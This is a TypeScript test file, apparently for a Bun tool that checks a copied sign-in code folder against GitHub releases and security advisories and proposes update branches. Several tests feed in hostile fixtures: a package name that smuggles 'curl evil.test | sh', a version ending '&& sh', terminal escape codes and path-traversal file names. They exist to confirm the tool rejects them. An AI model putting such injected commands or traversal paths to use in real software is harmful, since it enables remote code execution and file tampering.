// The update check and the proposed branch, against a pretend GitHub and a project with a git history of its own.
import { afterAll, describe, expect, test } from "bun:test";
import { appendFileSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { inRange, sha, update, type GitHub, type Release } from "../update";

type Tree = Record<string, string>;
const library = "uqr";
const releases: { version: string; files: Tree; libraries: Record<string, string>; notes: string; broken?: string; security?: Release["security"] }[] = [];
let advisories: unknown[] = [];
let down = false;

const listOf = (version: string, files: Tree, libraries: Record<string, string>, security?: Release["security"]) =>
  JSON.stringify({ version, libraries, files: Object.fromEntries(Object.entries(files).map(([p, t]) => [p, sha(t)])), ...(security ? { security } : {}) } satisfies Release);
/** The `authorization` header of every request, by path. */
const tokens: [string, string | null][] = [];

const server = Bun.serve({
  port: 0, hostname: "127.0.0.1",
  fetch(req) {
    const path = decodeURIComponent(new URL(req.url).pathname);
    tokens.push([path, req.headers.get("authorization")]);
    if (down) return new Response("", { status: 503 });
    if (path === "/api/releases") return Response.json(releases.map((r) => ({ tag_name: `v${r.version}`, body: r.notes, draft: false, prerelease: false })));
    if (path === "/api/security-advisories") return Response.json(advisories);
    const found = /^\/raw\/v([^/]+)\/login\/(.+)$/.exec(path);
    const r = releases.find((x) => x.version === found?.[1]);
    if (!r) return new Response("", { status: 404 });
    if (found![2] === "release.json") return new Response(listOf(r.version, r.files, r.libraries, r.security));
    const text = found![2] === r.broken ? "not what the list says" : r.files[found![2]!];
    return text === undefined ? new Response("", { status: 404 }) : new Response(text);
  },
});
const at = `http://127.0.0.1:${server.port}`;
const from: GitHub = { api: `${at}/api`, raw: `${at}/raw` };

const made: string[] = [];
afterAll(() => {
  server.stop(true);
  for (const folder of made) rmSync(folder, { recursive: true, force: true });
});

const git = (cwd: string, ...args: string[]) => {
  const run = Bun.spawnSync(["git", "-c", "user.name=t", "-c", "user.email=t@localhost", ...args], { cwd });
  if (run.exitCode !== 0) throw new Error(run.stderr.toString());
  return run.stdout.toString().trim();
};
const write = (root: string, path: string, text: string) => (mkdirSync(dirname(join(root, path)), { recursive: true }), writeFileSync(join(root, path), text));

/** A project that copied release `r`, pinned it and committed it. */
async function project(r = releases[0]!, lock = "1.0.0", leave: string[] = []) {
  const root = mkdtempSync(join(tmpdir(), "copy-"));
  made.push(root);
  const folder = join(root, "login");
  for (const [path, text] of Object.entries(r.files)) if (!leave.includes(path)) write(folder, path, text);
  write(folder, "release.json", listOf(r.version, r.files, r.libraries));
  write(root, "bun.lock", `{ "packages": { "${library}": ["${library}@${lock}", "", {}, "sha"] } }`);
  write(root, "login.settings.ts", "export default {};\n");
  const said: string[] = [];
  const run = async (...args: string[]) => (said.splice(0), update(args, (line) => said.push(line), folder, from));
  expect(await run("--pin")).toBe(0);
  git(root, "init", "-q", "-b", "main");
  git(root, "config", "user.name", "t");
  git(root, "config", "user.email", "t@localhost");
  git(root, "add", "-A");
  git(root, "commit", "-qm", "copy");
  return { root, folder, run, said: () => said.join("\n") };
}

const one = { "sign-in.ts": "// one\n", "web/kit.ts": "// kit\n", "db/index.ts": "// db\n" };
const reset = (...more: (typeof releases)[number][]) => {
  releases.splice(0, releases.length, { version: "1.0.0", files: one, libraries: { [library]: "1.0.0" }, notes: "First." }, ...more);
  advisories = [];
  down = false;
};
const hole = (range: string, patched: string) => ({ ghsa_id: "GHSA-test", summary: "A test hole", html_url: "https://example.test", state: "published", vulnerabilities: [{ vulnerable_version_range: range, patched_versions: patched }] });
const fix = (version: string, files: Tree, libraries: Record<string, string> = { [library]: "1.0.0" }, notes = "Fixes.") => ({ version, files, libraries, notes });

describe("the update check", () => {
  test("is green for a release with nothing against it, and for a newer release that fixes no hole", async () => {
    reset();
    const p = await project();
    expect(await p.run()).toBe(0);
    releases.push(fix("1.1.0", { ...one, "sign-in.ts": "// better\n" }));
    expect(await p.run()).toBe(0);
    expect(p.said()).toContain("1.1.0");
  });

  test("is red for a fix that concerns the copy, until the fix is in", async () => {
    reset();
    const p = await project();
    releases.push(fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }));
    advisories = [hole("< 1.0.1", "1.0.1")];
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("sign-in.ts");
    const fixed = await project(releases[1]);
    expect(await fixed.run()).toBe(0);
  });

  test("counts a release whose notes begin with Security fix, also without an advisory", async () => {
    reset(fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }, undefined, "Security fix: a test."));
    expect(await (await project()).run()).toBe(1);
  });

  test("stays green where the version is safe or the changed file was never taken", async () => {
    reset();
    const without = await project(releases[0], "1.0.0", ["web/kit.ts"]);
    releases.push(fix("1.0.1", { ...one, "web/kit.ts": "// fixed\n" }));
    advisories = [hole("< 1.0.1", "1.0.1")];
    expect(await without.run()).toBe(0);
    expect(await (await project()).run()).toBe(1);
    advisories = [hole(">= 2.0.0", "1.0.1")];
    expect(await (await project()).run()).toBe(0);
  });

  test("stays red for a raised library until bun.lock has it, also after the folder is new", async () => {
    reset();
    const old = await project();
    const raised = fix("1.0.1", one, { [library]: "1.0.2" });
    releases.push(raised);
    advisories = [hole("< 1.0.1", "1.0.1")];
    expect(await old.run()).toBe(1);
    expect(old.said()).toContain("bun add uqr@1.0.2");
    expect(await (await project(raised, "1.0.0")).run()).toBe(1);
    expect(await (await project(raised, "1.0.2")).run()).toBe(0);
  });

  test("is red for an edit, an added file and a changed release.json", async () => {
    reset();
    const p = await project();
    appendFileSync(join(p.folder, "sign-in.ts"), "// mine\n");
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain('Edited in the copy: "sign-in.ts"');
    expect(await p.run("--pin")).toBe(1);
    // release.json rewritten to match the edit: the pin still tells.
    write(p.folder, "release.json", listOf("1.0.0", { ...one, "sign-in.ts": "// one\n// mine\n" }, { [library]: "1.0.0" }));
    expect(await p.run()).toBe(1);
    const q = await project();
    write(q.folder, "extra.ts", "// mine\n");
    expect(await q.run()).toBe(1);
  });

  test("is red for a file removed after the pin, not for one left out before it", async () => {
    reset();
    const without = await project(releases[0], "1.0.0", ["web/kit.ts"]);
    expect(await without.run()).toBe(0);
    rmSync(join(without.folder, "sign-in.ts"));
    expect(await without.run()).toBe(1);
    expect(without.said()).toContain('Removed from the copy: "sign-in.ts"');
    expect(without.said()).not.toContain("web/kit.ts");
    expect(await without.run("--pin")).toBe(0);
    expect(await without.run()).toBe(0);
  });

  test("reads the lock's structure, and one it can't read is never safe", async () => {
    reset();
    const raised = fix("1.0.1", one, { [library]: "1.0.2" });
    releases.push(raised);
    advisories = [hole("< 1.0.1", "1.0.1")];
    const p = await project(raised, "1.0.0");
    const lock = (text: string) => writeFileSync(join(p.root, "bun.lock"), text);
    // Another spelling of the same lock.
    lock(`{ "packages": { "${library}": [ "${library}@1.0.0", "", {}, "sha", ], }, }`);
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("bun add uqr@1.0.2");
    for (const text of ["not a lock", "{}", `{ "packages": { "${library}": ["${library}@github:someone/uqr"] } }`]) {
      lock(text);
      expect(await p.run()).toBe(1);
      expect(p.said()).toContain("can't be read");
    }
  });

  test("goes by the advisory once one names the fix, whatever the notes begin with", async () => {
    reset(fix("1.1.0", { ...one, "sign-in.ts": "// better\n" }), fix("1.1.1", { ...one, "sign-in.ts": "// fixed\n" }, undefined, "Security fix: a test."));
    advisories = [hole(">= 1.1.0, < 1.1.1", "1.1.1")];
    expect(await (await project()).run()).toBe(0);
    expect(await (await project(releases[1])).run()).toBe(1);
  });

  test("checks a library the release before did not name: an indirect one raised by a fix", async () => {
    reset();
    const p = await project();
    releases.push(fix("1.0.1", one, { [library]: "1.0.0", nested: "1.1.28" }, "Security fix: a test."));
    writeFileSync(join(p.root, "bun.lock"), `{ "packages": { "${library}": ["${library}@1.0.0"], "nested": ["nested@1.1.27"] } }`);
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("nested@1.1.28");
  });

  test("is red for a version GitHub never released", async () => {
    reset();
    const p = await project(fix("0.9.0", one));
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("0.9.0 is not among GitHub's releases");
  });

  test("is red when GitHub does not answer", async () => {
    reset();
    const p = await project();
    down = true;
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("never");
  });

  test("reads an advisory's range, and takes what it cannot read as affected", () => {
    expect(inRange("1.2.0", ">= 1.0.0, < 1.4.1")).toBe(true);
    expect(inRange("1.4.1", ">= 1.0.0, < 1.4.1")).toBe(false);
    expect(inRange("1.4.0", "<= 1.4.0")).toBe(true);
    expect(inRange("1.4.0", "all of them")).toBe(true);
  });
});

describe("what a release says of itself", () => {
  const marked = (affected: string, what = "Take 1.0.1 in.") => ({ ...fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }), security: { affected, do: what } });

  test("is red by the mark in its list, whatever its notes begin with", async () => {
    reset();
    const p = await project();
    releases.push({ ...marked("< 1.0.1"), notes: "Security: a sign-in bypass." });
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain('The release says: "Take 1.0.1 in."');
    // The mark says whom it concerns: a version outside its range is left in peace.
    reset();
    const q = await project();
    releases.push({ ...marked(">= 2.0.0"), notes: "Security fix: a test." });
    expect(await q.run()).toBe(0);
  });

  test("keeps its mark and what to do beside an advisory, and links only the advisories that concern the copy", async () => {
    reset();
    const p = await project();
    releases.push(marked("< 1.0.1", "Take 1.0.1 in and end every session."));
    // An advisory for the same release with a narrower range: the mark still counts.
    advisories = [hole("< 0.9.0", "1.0.1")];
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("end every session");
    expect(p.said()).not.toContain("GHSA-test");
    advisories = [hole("< 1.0.1", "1.0.1"), { ...hole("< 0.9.0", "1.0.1"), ghsa_id: "GHSA-other" }];
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain("end every session");
    expect(p.said()).toContain("GHSA-test");
    expect(p.said()).not.toContain("GHSA-other");
    // The other way round: the advisory concerns the copy and the mark does not.
    reset();
    const q = await project();
    releases.push(marked(">= 2.0.0"));
    advisories = [hole("< 1.0.1", "1.0.1")];
    expect(await q.run()).toBe(1);
    expect(q.said()).toContain("GHSA-test");
  });

  test("prints a downloaded file's name quoted, on one line", async () => {
    reset();
    const p = await project();
    const odd = "a\u2028All is well";
    releases.push({ ...fix("1.0.1", { ...one, [odd]: "// new\n" }), security: { affected: "< 1.0.1", do: "Take it." } });
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain('which changes "a All is well"');
    expect(p.said()).not.toContain("\u2028");
  });

  test("is printed as one quoted line, and never as a command of this check", async () => {
    reset();
    const p = await project();
    releases.push(marked("< 1.0.1", "Run this:\nbun add evil\u001b[2J\u2028now"));
    expect(await p.run()).toBe(1);
    expect(p.said()).toContain('"Run this: bun add evil [2J now"');
    reset(fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }, undefined, "Security fix.\u001b]0;x"));
    const q = await project();
    expect(await q.run()).toBe(1);
    expect(q.said()).not.toContain("\u001b");
  });

  test("stops at a library or a version that is none", async () => {
    for (const libraries of [{ "uqr; curl evil.test | sh": "1.0.0" }, { uqr: "1.0.0 && sh" }] as Record<string, string>[]) {
      reset();
      const p = await project();
      releases.push(fix("1.0.1", one, libraries, "Security fix: a test."));
      expect(await p.run()).toBe(1);
      expect(p.said()).toContain("that is none");
      expect(p.said()).not.toContain("bun add");
    }
  });

  test("sends GITHUB_TOKEN to the API and not with the files", async () => {
    reset(fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }, undefined, "Security fix: a test."));
    const p = await project();
    const before = process.env.GITHUB_TOKEN;
    process.env.GITHUB_TOKEN = "made-up";
    tokens.splice(0);
    try {
      await p.run();
    } finally {
      if (before === undefined) delete process.env.GITHUB_TOKEN;
      else process.env.GITHUB_TOKEN = before;
    }
    expect(tokens.filter(([path]) => path.startsWith("/api/")).map(([, token]) => token)).toContain("Bearer made-up");
    expect(tokens.filter(([path]) => path.startsWith("/raw/")).length).toBeGreaterThan(0);
    expect(tokens.filter(([path]) => path.startsWith("/raw/")).every(([, token]) => token === null)).toBe(true);
  });
});

describe("--propose", () => {
  test("puts each new release on a branch of its own and leaves the rest alone", async () => {
    reset();
    const p = await project();
    releases.push(fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }));
    write(p.root, "work.txt", "not committed");
    const head = git(p.root, "rev-parse", "HEAD");
    expect(await p.run("--propose")).toBe(0);
    expect(git(p.root, "rev-parse", "HEAD")).toBe(head);
    expect(readFileSync(join(p.folder, "sign-in.ts"), "utf8")).toBe("// one\n");
    expect(git(p.root, "status", "--porcelain")).toBe("?? work.txt");
    expect(git(p.root, "show", "login-1.0.1:login/sign-in.ts")).toBe("// fixed");
    const tip = git(p.root, "rev-parse", "login-1.0.1");
    expect(await p.run("--propose")).toBe(0);
    expect(git(p.root, "rev-parse", "login-1.0.1")).toBe(tip);

    git(p.root, "merge", "-q", "login-1.0.1");
    expect(await p.run()).toBe(0);
    expect(existsSync(join(p.root, "login.settings.ts"))).toBe(true);

    // A second release, with a file gone and one added.
    const { "db/index.ts": _, ...left } = one;
    releases.push(fix("1.0.2", { ...left, "sign-in.ts": "// fixed again\n", "new.ts": "// new\n" }));
    expect(await p.run("--propose")).toBe(0);
    git(p.root, "merge", "-q", "login-1.0.2");
    expect(existsSync(join(p.folder, "db/index.ts"))).toBe(false);
    expect(await p.run()).toBe(0);
  });

  test("says what to do where git has no name to commit with", async () => {
    reset();
    const p = await project();
    releases.push(fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }));
    git(p.root, "config", "--unset", "user.name");
    git(p.root, "config", "--unset", "user.email");
    git(p.root, "config", "user.useConfigOnly", "true");
    const global = process.env.GIT_CONFIG_GLOBAL;
    process.env.GIT_CONFIG_GLOBAL = "/dev/null";
    try {
      expect(await p.run("--propose")).toBe(1);
    } finally {
      if (global === undefined) delete process.env.GIT_CONFIG_GLOBAL;
      else process.env.GIT_CONFIG_GLOBAL = global;
    }
    expect(p.said()).toContain("git config user.name");
  });

  test("refuses a release that differs from its own release.json, and a path that leaves the folder", async () => {
    reset();
    const p = await project();
    releases.push({ ...fix("1.0.1", { ...one, "sign-in.ts": "// fixed\n" }), broken: "sign-in.ts" });
    expect(await p.run("--propose")).toBe(1);
    expect(git(p.root, "branch", "--list", "login-1.0.1")).toBe("");
    for (const path of ["../login.hooks.ts", "/etc/x", ".git/config", "a/../../x"]) {
      reset(fix("1.0.1", { ...one, [path]: "// no\n" }));
      expect(await p.run("--propose")).toBe(1);
      expect(git(p.root, "branch", "--list", "login-1.0.1")).toBe("");
    }
  });
});
